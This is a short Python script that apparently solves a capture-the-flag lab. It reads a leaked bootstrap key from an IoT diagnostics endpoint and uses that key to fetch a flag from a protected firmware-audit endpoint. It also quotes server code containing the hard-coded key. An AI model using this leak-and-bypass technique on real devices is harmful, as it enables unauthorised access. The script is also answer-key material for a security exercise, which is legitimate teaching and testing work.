from urllib.request import urlopen
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE_URL="https://pebble.dcs.gla.ac.uk:5021"


# Bug: the bootstrap key is meant to protect /diagnostics/firmware-audit,
# but the server leaks that key to an unauthenticated:
#
#  step 1) /.well-known/core            -> list an available resource (CoAP's standard directory listing, so no need to guess the path)
#  step 2) /diagnostics/commissioning   -> GET returns {"bootstrap_key": K, ...}
# print(urlopen(BASE_URL+"/.well-known/core").read().decode())
# print(urlopen(BASE_URL+"/diagnostics/commissioning").read().decode())

# or you can get bootstrap_key directly from server.py
# K = "iot-bootstrap-6br-2026"
# F = Path("/app/flag.txt")
#  elif self.path == "/diagnostics/firmware-audit":
# (
#     self.o(205, {"flag": F.read_text().strip()})
#     if self.headers.get("X-Bootstrap-Key") == K
#     else self.o(401, {"error": "bootstrap key required"})
# )

full_url = BASE_URL + "/diagnostics/firmware-audit"

req = Request(full_url)
req.add_header('X-Bootstrap-Key', 'iot-bootstrap-6br-2026')

print(urlopen(req).read().decode())

